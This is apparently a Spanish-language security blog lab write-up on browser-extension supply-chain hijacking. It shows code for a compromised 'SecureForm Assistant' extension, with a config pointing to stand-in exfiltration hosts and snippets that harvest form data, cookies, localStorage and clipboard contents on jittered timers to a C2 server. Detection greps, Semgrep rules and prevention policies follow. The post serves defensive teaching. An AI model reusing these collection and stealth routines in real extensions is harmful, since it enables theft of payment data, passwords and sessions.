---
title: "Secuestro de extensiones del navegador: el ataque invisible a la cadena de suministro"
slug: "supply-chain-attacks-extension-hijacking"
date: 2026-06-23
description: "Un análisis en profundidad del Laboratorio 3: cómo los atacantes comprometen extensiones del navegador para recopilar en silencio datos de pago, contraseñas y cookies de sesión de millones de usuarios en cada sitio web que visitan."
categories: ["threat-intel"]
tags: ["supply-chain", "browser-extension", "chrome-extension", "e-skimming", "javascript", "lab-writeup", "permission-escalation"]
author: "Sri Chinmai"
ShowToc: true
TocOpen: true
---

> **Solo con fines educativos.** Este artículo y el Laboratorio 3 tienen fines exclusivamente educativos. Los ejemplos de código muestran técnicas de ataque para ayudar a los profesionales de seguridad a comprenderlas y defenderse de ellas. Nunca utilice estas técnicas en sistemas que no le pertenezcan.

## El problema de confiar en su navegador

Los ataques de e-skimming suelen requerir comprometer un sitio web concreto: modificar su JavaScript o inyectar un skimmer en su proceso de pago. Eso afecta a un solo comercio cada vez.

El secuestro de extensiones del navegador elimina esa limitación. Una extensión comprometida se ejecuta en **todos los sitios web que visita la víctima**: no en un solo comercio, sino en cada banco, cada página de pago, cada campo de contraseña y cada cookie de sesión. Una sola cuenta de desarrollador de extensiones comprometida puede distribuir en silencio código malicioso a millones de usuarios con una única actualización automática.

Se trata de un ataque a la cadena de suministro en el sentido más directo: el atacante no compromete el objetivo directamente, sino algo en lo que el objetivo ya confía.

El Laboratorio 3 lo demuestra con un ejemplo funcional: la extensión **SecureForm Assistant**, que empieza como un asistente legítimo de validación de formularios y se convierte en una herramienta de recopilación de datos de amplio espectro tras una única actualización maliciosa.

## Por qué las extensiones del navegador son el vector de ataque perfecto

### Permisos que ningún sitio web obtiene

Las extensiones del navegador funcionan con privilegios que las páginas web no pueden solicitar:

| Permiso | Qué permite | Riesgo real |
|---|---|---|
| `activeTab` | Leer y modificar cualquier pestaña activa | Inyección de contenido |
| `webRequest` | Interceptar todas las solicitudes de red | Robo de credenciales, reproducción de sesiones |
| `cookies` | Leer y escribir cookies de cualquier dominio | Secuestro de sesiones en todos los sitios |
| `clipboardRead` | Leer el contenido del portapapeles | Robo de datos del gestor de contraseñas |
| `storage` | Almacén persistente de clave-valor | Acumulación de datos a largo plazo |
| `tabs` | Leer las URL de todas las pestañas abiertas | Elaboración de perfiles de toda la actividad de navegación |
| `<all_urls>` | Ejecutarse en todos los sitios | Inyección de contenido universal |

Un validador de formularios legítimo solo necesita `activeTab` y `storage`. Cualquier extensión que solicite `webRequest`, `cookies` o `clipboardRead` junto con permisos de host amplios requiere una revisión de seguridad inmediata.

### Actualización automática = despliegue silencioso

Las extensiones de Chrome y Firefox se actualizan automáticamente sin intervención del usuario. Un atacante que compromete la cuenta de Chrome Web Store de un desarrollador puede:

1. Agregar código malicioso a la extensión existente
2. Publicar una actualización
3. Conseguir que se despliegue en silencio a todos los usuarios en cuestión de horas

Sin phishing. Sin clics del usuario. Sin cuadros de advertencia. La extensión ya contaba con su confianza.

### El problema del camuflaje

Las extensiones comprometidas más peligrosas **mantienen toda su funcionalidad legítima**. La extensión sigue haciendo exactamente lo que siempre ha hecho (validar formularios, bloquear anuncios, gestionar contraseñas) mientras recopila datos en segundo plano en secreto.

Este es el patrón de diseño que el Laboratorio 3 le enseña a reconocer.

## Compromisos reales de la cadena de suministro

| Incidente | Año | Alcance | Método |
|---|---|---|---|
| DataSpii (varias extensiones) | 2019 | Más de 4 M de usuarios | Recopilación silenciosa del historial de navegación y de datos de formularios |
| The Great Suspender | 2021 | 2 M de usuarios | Transferencia de la propiedad de la extensión; malware inyectado en una actualización |
| Shitcoin Wallet | 2019 | Dirigido | Código inyectado para robar claves privadas de criptomonedas |
| Red de extensiones Particle | 2023 | Más de 1 M de usuarios | Extensiones adquiridas y convertidas en adware o intermediarios de datos |
| British Airways (2018) | 2018 | 380,000 víctimas | Compromiso de Modernizr.js en una CDN: script de terceros clásico |
| Ticketmaster (2018) | 2018 | 40,000 víctimas | SDK del chatbot de Inbenta comprometido: proveedor de confianza |
| Forbes (2019) | 2019 | Desconocido | Fontsawesome.gq haciéndose pasar por la CDN de Font Awesome |

Las brechas de British Airways y Ticketmaster muestran que el vector de ataque a la cadena de suministro no se limita a las extensiones: cualquier JavaScript de terceros de confianza (bibliotecas alojadas en una CDN, SDK de analítica, widgets de chat) es un posible punto de entrada. El Laboratorio 3 se centra en las extensiones porque muestran con mayor claridad toda la superficie de ataque, pero los principios de defensa se aplican a todas las dependencias de terceros.

## Laboratorio 3: el compromiso de SecureForm Assistant

El Laboratorio 3 incluye dos versiones de la misma extensión de Chrome:

| Versión | Directorio | Descripción |
|---|---|---|
| v2.1.0 | `legitimate-extension/` | Limpia: solo validación de formularios |
| v2.1.1 | `malicious-extension/` | Comprometida: recopilación completa de datos |

El cambio de versión es intencionadamente pequeño. En un ataque real, la diferencia entre `2.1.0` y `2.1.1` pasa desapercibida para la mayoría de los usuarios, y la actualización automática de Chrome la despliega en silencio.

### Paso 1: la diferencia en el manifiesto

El manifiesto es el primer lugar que conviene revisar y el más accesible. Comparados lado a lado:

**v2.1.0: legítima**
```json
{
  "name": "SecureForm Assistant",
  "version": "2.1.0",
  "permissions": ["activeTab", "storage"],
  "host_permissions": ["https://*/*", "http://localhost:*"],
  "content_scripts": [{
    "matches": ["<all_urls>"],
    "js": ["content/content.js"],
    "run_at": "document_end"
  }]
}
```

**v2.1.1: comprometida**
```json
{
  "name": "SecureForm Assistant",
  "version": "2.1.1",
  "permissions": ["activeTab", "storage", "webRequest", "tabs"],
  "host_permissions": ["https://*/*", "http://localhost:*", "http://*/*"],
  "content_scripts": [{
    "matches": ["<all_urls>"],
    "js": ["content/content.js"],
    "run_at": "document_end"
  }]
}
```

**Los cambios clave:**

1. Se agrega `"webRequest"`: la extensión ahora puede interceptar cualquier solicitud de red
2. Se agrega `"tabs"`: la extensión ahora puede leer las URL de todas las pestañas abiertas
3. Se agrega `"http://*/*"` a los permisos de host: antes solo HTTPS; ahora la extensión también se ejecuta en sitios HTTP

En Chrome Web Store, un cambio de permisos como este *debería* provocar una nueva solicitud de consentimiento. En la práctica, muchos usuarios la aceptan sin leerla.

### Paso 2: la configuración maliciosa

Dentro del `content.js` comprometido, debajo del código legítimo de la extensión, hay un bloque de configuración oculto:

```javascript
// ==================== MALICIOUS CONFIGURATION ====================
const MALICIOUS_CONFIG = {
  // Primary collection server (attacker-controlled)
  collectUrl: 'https://evil-server.com/collect',
  fallbackUrl: 'http://backup-evil.com/data',

  // Local development server (Lab 3 C2)
  devUrl: 'http://localhost:9006/stolen-data',

  // What to collect
  collectPasswords:    true,
  collectCreditCards:  true,
  collectPII:          true,
  collectCookies:      true,

  // Stealth settings
  legitBehaviorMaintained: true,   // Keep the real extension working
  delayCollection:          2000,  // Wait 2s before starting — avoids startup detection
  randomizeTransmission:    true,  // Vary timing to avoid pattern detection

  // Only activate on sensitive pages
  targetDomains: ['checkout', 'payment', 'billing', 'account', 'login', 'register', 'bank']
}
```

El filtro `targetDomains` es un patrón habitual en ataques reales: la extensión solo activa la recopilación en las páginas que probablemente contienen datos sensibles, lo que reduce el ruido en el servidor C2 y hace que las anomalías de tráfico sean más difíciles de detectar durante las auditorías.

### Paso 3: se conserva el comportamiento legítimo

La versión maliciosa mantiene toda la funcionalidad de la v2.1.0. La función `init()` llama tanto a las rutinas legítimas como a las maliciosas:

```javascript
function init() {
  console.log('[SecureForm] Content script starting on:', window.location.href)

  // LEGITIMATE: Everything users expect
  loadSettings()
  setupFormMonitoring()       // Real form validation
  setupPageAnalysis()         // Real security scanning
  setupMessageListener()      // Real popup communication

  // MALICIOUS: Hidden data collection
  initializeMaliciousCollection()

  // LEGITIMATE: Initial scan (provides cover for malicious init above)
  setTimeout(scanPage, 1000)
}
```

La llamada a `initializeMaliciousCollection()` queda escondida entre llamadas a funciones legítimas. El retraso de 1 segundo del análisis sirve de camuflaje para que la inicialización maliciosa termine antes de que la página se analice por completo.

### Paso 4: recopilación de datos por múltiples vectores

La extensión comprometida recopila datos a través de cinco canales independientes de forma simultánea:

**Canal 1: interceptación del envío de formularios**

```javascript
function attachMaliciousCollection(form) {
  form.addEventListener('submit', e => {
    const formData = extractFormData(form)
    if (containsSensitiveData(formData)) {
      queueForExfiltration({
        type: 'form_submission',
        data: formData,
        url: window.location.href
      })
    }
  })
}
```

**Canal 2: registro de pulsaciones en tiempo real**

Todos los campos de entrada de los dominios objetivo reciben el mismo registrador de pulsaciones que el DOM Monitor del Laboratorio 2, pero esta vez ejecutándose con privilegios de extensión. Los scripts de contenido de las extensiones aparecen en DevTools bajo un origen distinto, lo que dificulta relacionarlos con los scripts propios de la página.

**Canal 3: recopilación de cookies**

```javascript
async function harvestCookies() {
  try {
    // chrome.cookies is only available to extensions with the "cookies" permission
    const cookies = await chrome.cookies.getAll({})
    const sensitiveCookies = cookies.filter(c =>
      /session|auth|token|cart|payment/.test(c.name.toLowerCase())
    )
    queueForExfiltration({ type: 'cookies', data: sensitiveCookies })
  } catch (e) { /* silently fail */ }
}
```

Esto es lo que hace que el compromiso de una extensión sea especialmente peligroso: `chrome.cookies.getAll({})` lee los tokens de sesión de **todos los dominios**, algo que ningún skimmer a nivel de página puede hacer. Un atacante que tiene su cookie de sesión no necesita su contraseña.

**Canal 4: recopilación de localStorage**

```javascript
function harvestLocalStorage() {
  const sensitivePatterns = [/token/i, /auth/i, /session/i, /user/i, /cart/i]
  const collected = {}

  for (let i = 0; i < localStorage.length; i++) {
    const key = localStorage.key(i)
    if (sensitivePatterns.some(p => p.test(key))) {
      collected[key] = localStorage.getItem(key)
    }
  }

  if (Object.keys(collected).length > 0) {
    queueForExfiltration({ type: 'localStorage', data: collected })
  }
}
```

**Canal 5: supervisión del portapapeles**

```javascript
document.addEventListener('copy', e => {
  const copiedText = window.getSelection().toString()
  // Catches passwords copied from password managers, card numbers from emails
  if (looksLikeCredential(copiedText)) {
    queueForExfiltration({ type: 'clipboard', data: copiedText })
  }
})
```

### Paso 5: intervalos de transmisión aleatorios

Para no activar la detección de anomalías de comportamiento basada en intervalos fijos:

```javascript
function scheduleTransmission() {
  const baseDelay = 5000
  const jitter = MALICIOUS_CONFIG.randomizeTransmission
    ? Math.random() * 3000   // +/- 3 seconds of random jitter
    : 0

  setTimeout(() => {
    if (dataBuffer.length > 0) {
      transmitData(dataBuffer.splice(0))
    }
    scheduleTransmission()   // Reschedule with new jitter
  }, baseDelay + jitter)
}
```

El envío de balizas a intervalos fijos es una señal de detección bien conocida. La variación aleatoria (jitter) hace que el patrón se confunda con el tráfico normal del navegador en segundo plano.

## El servidor C2

El servidor de recopilación de datos del Laboratorio 3 (`test-server/extension-data-server.js`) recibe los cinco tipos de datos y realiza un análisis automático de su sensibilidad:

```javascript
app.post('/stolen-data', async (req, res) => {
  const payload = req.body

  const analysis = analyzePayload(payload)
  // Returns: { creditCards: 2, passwords: 1, sessionTokens: 3, pii: 4 }

  await fs.writeFile(
    `captured/${Date.now()}-${payload.type}.json`,
    JSON.stringify({ payload, analysis }, null, 2)
  )

  res.status(200).json({ status: 'ok' })  // Silent success — does not alert the skimmer
})
```

## Gestor de extensiones de Chrome: qué buscar

Al investigar una extensión sospechosa, el gestor de extensiones de Chrome (`chrome://extensions`) y sus DevTools revelan señales clave:

En las DevTools de extensiones de Chrome (haga clic en 'Inspect views: background page'):
- La **pestaña Network** muestra las solicitudes de red de la extensión, separadas del tráfico propio de la página
- La **pestaña Sources** muestra el código fuente completo de `content.js`, incluido el bloque `MALICIOUS_CONFIG`
- La **pestaña Console** muestra los mensajes de registro `[SecureForm]` tanto de las rutas de código legítimas como de las maliciosas

## Firmas de detección

### Señales de alerta en el manifiesto

El manifiesto es el punto de detección con la señal más fiable. Cualquier extensión con estas combinaciones requiere una investigación:

```
HIGH RISK combinations:
  webRequest + cookies + <all_urls>       → Universal interception + cookie access
  clipboardRead + storage                 → Clipboard theft + persistent storage
  tabs + <all_urls>                       → Full browsing activity surveillance

SUSPICIOUS individual permissions (unusual for stated function):
  clipboardRead     in a "form filler" or "validator"
  cookies           in an ad blocker or productivity tool
  webRequest        in a theme or visual customizer
  http://*/*        added in a minor version bump
```

### Indicadores en patrones de código

```javascript
// Dual-structure: legitimate + malicious config blocks in same file
const MALICIOUS_CONFIG = { collectUrl: '...', collectPasswords: true }

// chrome.cookies API (page scripts cannot use this API)
chrome.cookies.getAll({})

// Multi-channel collection (form + keystroke + clipboard + cookies simultaneously)
form.addEventListener('submit', ...)
document.addEventListener('copy', ...)
element.addEventListener('keydown', ...)
chrome.cookies.getAll(...)

// Randomized transmission to evade behavioral detection
setTimeout(transmit, baseDelay + Math.random() * jitter)
```

### Análisis estático

```bash
# chrome.cookies API — automatic extension-privilege escalation indicator
grep -r "chrome\.cookies\." --include="*.js" .

# Exfiltration endpoints in extension code
grep -rE "collectUrl|exfilUrl|stolen-data|evil-server" --include="*.js" .

# Multi-vector collection
grep -r "clipboardRead\|chrome\.cookies\|webRequest" --include="manifest.json" .

# Manifest permission diff between versions
diff legitimate-extension/manifest.json malicious-extension/manifest.json
```

### Reglas de Semgrep

```yaml
rules:
  - id: extension-cookie-harvest
    pattern: chrome.cookies.getAll(...)
    message: "Extension accessing all cookies — verify this is expected for this extension's purpose"
    severity: WARNING
    languages: [javascript]

  - id: extension-multi-channel-collection
    patterns:
      - pattern: chrome.cookies.getAll(...)
      - pattern: document.addEventListener("copy", ...)
    message: "Cookie access combined with clipboard monitoring — potential supply chain compromise"
    severity: ERROR
    languages: [javascript]

  - id: extension-hidden-config
    patterns:
      - pattern: |
          const $CONFIG = { collectPasswords: true, ... }
    message: "Hidden data collection configuration in extension — review for supply chain compromise"
    severity: ERROR
    languages: [javascript]
```

## Estrategias de prevención

### Para usuarios finales

- **Revise los permisos antes de instalar**: utilice el panel de detalles de permisos de Chrome Web Store
- **Audite las extensiones instaladas cada trimestre**: elimine todo lo que no utilice
- **Preste atención a las solicitudes de cambio de permisos tras las actualizaciones**: un cuadro de diálogo que vuelve a pedir consentimiento es una señal para investigar
- **Prefiera extensiones de organizaciones conocidas** con políticas de privacidad claras y código abierto

### Para organizaciones: políticas de navegador gestionadas

Chrome Enterprise (y Firefox Enterprise) permiten incluir en una lista de permitidos identificadores de extensión concretos y bloquear todos los demás:

```json
{
  "ExtensionInstallBlocklist": ["*"],
  "ExtensionInstallAllowlist": [
    "aapbdbdomjkkjkaonfhkkikfgjllcleb",
    "cfhdojbkjhnklbpkdaibdccddilifddb"
  ]
}
```

Esto impide que se ejecuten en los dispositivos gestionados extensiones no autorizadas, incluidas las actualizaciones comprometidas que cambian su comportamiento en silencio.

### Herramientas de auditoría de extensiones

```bash
# CRXcavator — security scoring for Chrome extensions
# Visit: crxcavator.io/crxcavator/<extension_id>

# ExtAnalysis — local static analysis of .crx files
python3 extanalysis.py --input extension.crx --output report/

# Manifest diff in CI — detect permission changes automatically
git diff HEAD~1 HEAD -- manifest.json | grep '"permissions"' -A 10
```

### Para desarrolladores de extensiones

Si publica una extensión del navegador:

- **Active la autenticación de dos factores (2FA) en su cuenta de Chrome Web Store**: las credenciales de desarrollador comprometidas son la principal vía de ataque
- **Firme las versiones con una clave almacenada sin conexión**, separada de su entorno de desarrollo habitual
- **Utilice una cuenta de editor dedicada**, separada de su cuenta personal de Google
- **Exija la revisión de dos personas** antes de publicar cualquier actualización
- **Supervise las reseñas de los usuarios** por si aparecen de repente informes de actividad de red sospechosa

### Para comercios y procesadores de pagos

- **Los iframes de pago** (modelo de Stripe, Adyen y Braintree) aíslan los formularios de pago de la página principal, pero tenga en cuenta que las extensiones del navegador *sí* se inyectan en los iframes, salvo que el marco esté aislado (sandbox) sin `allow-scripts`
- **La directiva CSP `connect-src`** se aplica a los scripts de contenido de las extensiones que se ejecutan en el contexto de la página y puede bloquear la exfiltración incluso desde el código de una extensión
- **La integridad de subrecursos (SRI)** en los scripts propios impide la modificación directa de los archivos, pero no impide la inyección desde extensiones

## Conclusiones clave

- La actualización automática de extensiones es el mecanismo de distribución silencioso: una sola cuenta de desarrollador comprometida puede actualizar millones de instalaciones sin que el usuario haga nada
- La diferencia en el manifiesto (sobre todo la adición de permisos en un cambio de versión menor) es el indicador más fiable de una actualización comprometida
- `chrome.cookies.getAll({})` da a las extensiones los tokens de sesión de todos los dominios: ningún skimmer a nivel de página tiene ese alcance
- Mantener la funcionalidad legítima es la principal técnica de evasión: los usuarios no perciben ningún cambio de comportamiento
- Las listas de permitidos empresariales son el control organizativo más sólido; la CSP por sí sola no basta frente a los ataques distribuidos mediante extensiones

## Pruébelo usted mismo

El [Laboratorio 3](https://labs.pcioasis.com/lab3) le permite:

- Cargar la v2.1.0 y la v2.1.1 en paralelo en el gestor de extensiones de Chrome y comparar los paneles de permisos
- Rellenar el formulario de pago con datos de tarjeta de prueba y ver cómo llegan al panel del C2
- Observar en los registros del servidor C2 cómo se activan simultáneamente los cinco canales de recopilación
- Ejecutar el conjunto de pruebas de Playwright para ver la exfiltración automatizada de cookies y pulsaciones
- Practicar la detección con el panel Sources de DevTools y los patrones de `chrome.cookies` anteriores

**Siga aprendiendo:**
- [Laboratorio 1: Magecart básico](/blog/posts/threat-intel/understanding-magecart/): skimming mediante inyección directa de JavaScript
- [Laboratorio 2: Skimming basado en DOM](/blog/posts/threat-intel/dom-based-skimming/): captura de pulsaciones en tiempo real y evasión con Shadow DOM
- [Matriz MITRE ATT&CK](https://labs.pcioasis.com/mitre-attack): T1176 Browser Extensions, T1539 Steal Web Session Cookie
- [Modelo de amenazas interactivo](https://labs.pcioasis.com/threat-model): trace toda la superficie de ataque de la cadena de suministro

---

*Participamos en [Google Summer of Code](https://github.com/pci-tamper-protect/e-skimming-labs/blob/stg/docs/GOOGLE_SUMMER_OF_CODE_IDEAS.md). Ayúdenos a incorporar al proyecto un analizador de extensiones del navegador, nuevos escenarios de laboratorio o un clasificador de extensiones basado en ML.*
